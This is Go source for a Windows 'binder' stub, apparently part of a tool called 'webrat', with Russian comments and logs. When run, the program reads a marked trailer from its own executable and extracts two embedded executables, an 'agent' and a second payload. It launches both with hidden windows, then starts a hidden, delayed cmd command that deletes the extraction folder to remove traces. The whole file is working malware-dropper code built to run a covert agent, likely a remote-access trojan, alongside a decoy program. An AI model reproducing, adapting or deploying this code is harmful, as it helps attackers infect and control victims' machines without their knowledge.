//go:build windows

package main

import (
	"bytes"
	"crypto/rand"
	"encoding/binary"
	"encoding/hex"
	"fmt"
	"io"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"syscall"
	"time"
)

const tailLen = 90

var magic = []byte("WRBNDR01")

func main() {
	marker()
	if err := run(); err != nil {
		logf("ПРОВАЛ: %v", err)
	}
}

func marker() {
	p := filepath.Join(logDir(), "stub_alive.txt")
	f, err := os.OpenFile(p, os.O_CREATE|os.O_WRONLY|os.O_APPEND, 0o644)
	if err != nil {
		return
	}
	defer f.Close()
	fmt.Fprintf(f, "%s pid=%d\n", time.Now().Format("15:04:05"), os.Getpid())
}

func logDir() string {
	dir := filepath.Join(os.TempDir(), "webrat")
	if os.MkdirAll(dir, 0o755) == nil {
		return dir
	}
	base, err := os.UserCacheDir()
	if err != nil {
		return os.TempDir()
	}
	dir = filepath.Join(base, "webrat")
	os.MkdirAll(dir, 0o755)
	return dir
}

func logf(format string, a ...any) {
	f, err := os.OpenFile(filepath.Join(logDir(), "binder.log"), os.O_CREATE|os.O_WRONLY|os.O_APPEND, 0o644)
	if err != nil {
		return
	}
	defer f.Close()
	fmt.Fprintf(f, "%s %s\n", time.Now().Format("15:04:05"), fmt.Sprintf(format, a...))
}

// рабочий каталог: %LOCALAPPDATA%, при сбое — %TEMP%
func workRoot() string {
	base := os.Getenv("LOCALAPPDATA")
	if base == "" {
		return os.TempDir()
	}
	dir := filepath.Join(base, "wr")
	if os.MkdirAll(dir, 0o755) != nil {
		return os.TempDir()
	}
	return dir
}

func run() error {
	self, err := os.Executable()
	if err != nil {
		return fmt.Errorf("os.Executable: %w", err)
	}
	f, err := os.Open(self)
	if err != nil {
		return fmt.Errorf("не открыть себя (%s): %w", self, err)
	}
	defer f.Close()

	st, err := f.Stat()
	if err != nil {
		return fmt.Errorf("stat: %w", err)
	}
	size := st.Size()
	logf("старт, размер %d, путь %s", size, self)
	if size < tailLen+64 {
		return fmt.Errorf("файл слишком мал: %d", size)
	}

	tail := make([]byte, tailLen)
	if _, err := f.ReadAt(tail, size-tailLen); err != nil {
		return fmt.Errorf("чтение хвоста: %w", err)
	}
	if !bytes.Equal(tail[82:90], magic) {
		return fmt.Errorf("нет метки в хвосте: %q", tail[82:90])
	}

	agentLen := int64(binary.LittleEndian.Uint64(tail[0:8]))
	payLen := int64(binary.LittleEndian.Uint64(tail[8:16]))
	nameLen := int(binary.LittleEndian.Uint16(tail[16:18]))
	if nameLen > 64 {
		nameLen = 64
	}
	logf("agentLen=%d payLen=%d nameLen=%d", agentLen, payLen, nameLen)
	if agentLen <= 0 || payLen <= 0 {
		return fmt.Errorf("нулевые длины")
	}

	payOff := size - tailLen - payLen
	agentOff := payOff - agentLen
	if agentOff < 0 {
		return fmt.Errorf("отрицательное смещение агента: %d", agentOff)
	}
	logf("agentOff=%d payOff=%d", agentOff, payOff)

	dir, err := os.MkdirTemp(workRoot(), "wr_")
	if err != nil {
		return fmt.Errorf("temp: %w", err)
	}
	logf("каталог %s", dir)

	agentName := "wrsvc_" + randHex(3) + ".exe"
	payName := safeName(strings.TrimRight(string(tail[18:18+nameLen]), "\x00"))
	if strings.EqualFold(payName, agentName) {
		payName = "p_" + payName
	}
	agentPath := filepath.Join(dir, agentName)
	payPath := filepath.Join(dir, payName)

	// 1. агент — payload пойдёт дальше даже если агент упадёт
	if err := extract(f, agentOff, agentLen, agentPath); err != nil {
		logf("агент не извлёкся: %v", err)
	} else if err := isMZ(agentPath); err != nil {
		logf("агент не PE: %v", err)
	} else {
		ac := exec.Command(agentPath)
		ac.Dir = dir
		ac.SysProcAttr = &syscall.SysProcAttr{HideWindow: true}
		if err := ac.Start(); err != nil {
			logf("агент не стартовал: %v", err)
		} else {
			logf("агент запущен pid=%d", ac.Process.Pid)
		}
	}

	time.Sleep(1200 * time.Millisecond)

	// 2. payload — напрямую, cmd/start только как запасной путь
	if err := extract(f, payOff, payLen, payPath); err != nil {
		logf("payload не извлёкся: %v", err)
	} else if err := isMZ(payPath); err != nil {
		logf("payload не PE: %v", err)
	} else {
		pc := exec.Command(payPath)
		pc.Dir = dir
		pc.SysProcAttr = &syscall.SysProcAttr{HideWindow: true}
		if err := pc.Start(); err != nil {
			logf("payload не стартовал (%v), пробую start", err)
			sc := exec.Command("cmd", "/c", "start", "", payPath)
			sc.Dir = dir
			sc.SysProcAttr = &syscall.SysProcAttr{HideWindow: true}
			if err := sc.Start(); err != nil {
				logf("start тоже не сработал: %v", err)
			}
		} else {
			logf("payload запущен pid=%d (%s)", pc.Process.Pid, payName)
		}
	}

	// 3. уборка: ping, а не timeout (timeout без консоли падает сразу)
	cl := exec.Command("cmd", "/c", `ping -n 120 127.0.0.1 >nul & rd /s /q "`+dir+`"`)
	cl.SysProcAttr = &syscall.SysProcAttr{HideWindow: true}
	if err := cl.Start(); err != nil {
		logf("уборка не стартовала: %v", err)
	}
	logf("готово")
	return nil
}

func extract(f *os.File, off, n int64, dst string) error {
	if _, err := f.Seek(off, 0); err != nil {
		return err
	}
	out, err := os.Create(dst)
	if err != nil {
		return err
	}
	defer out.Close()
	_, err = io.CopyN(out, f, n)
	return err
}

func isMZ(p string) error {
	f, err := os.Open(p)
	if err != nil {
		return err
	}
	defer f.Close()
	b := make([]byte, 2)
	if _, err := io.ReadFull(f, b); err != nil {
		return err
	}
	if b[0] != 'M' || b[1] != 'Z' {
		return fmt.Errorf("нет MZ")
	}
	return nil
}

func safeName(s string) string {
	s = filepath.Base(strings.TrimSpace(s))
	if s == "" || s == "." || s == ".." {
		return "file.exe"
	}
	s = strings.Map(func(r rune) rune {
		if strings.ContainsRune(`\/:*?"<>|`, r) || r < 32 {
			return '_'
		}
		return r
	}, s)
	if len(s) > 64 {
		s = s[:64]
	}
	return s
}

func randHex(n int) string {
	b := make([]byte, n)
	rand.Read(b)
	return hex.EncodeToString(b)
}
